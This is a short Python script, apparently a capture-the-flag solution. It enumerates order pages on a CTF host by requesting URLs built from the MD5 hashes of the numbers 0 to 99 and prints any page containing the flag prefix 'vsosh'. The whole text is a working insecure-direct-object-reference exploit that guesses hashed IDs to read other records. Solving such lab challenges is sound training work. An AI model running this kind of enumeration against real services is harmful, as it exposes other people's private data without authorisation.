import requests, hashlib
url = 'https://5d4c671d-d02d-43b1-ab1a-bc93c5f206bd.ctf.ctfinf.ru/orders/'
s = requests.Session()
for x in range(100):
    id = hashlib.md5(str(x).encode()).hexdigest()
    get = s.get(url + id).text
    if 'vsosh' in get:
        print(get)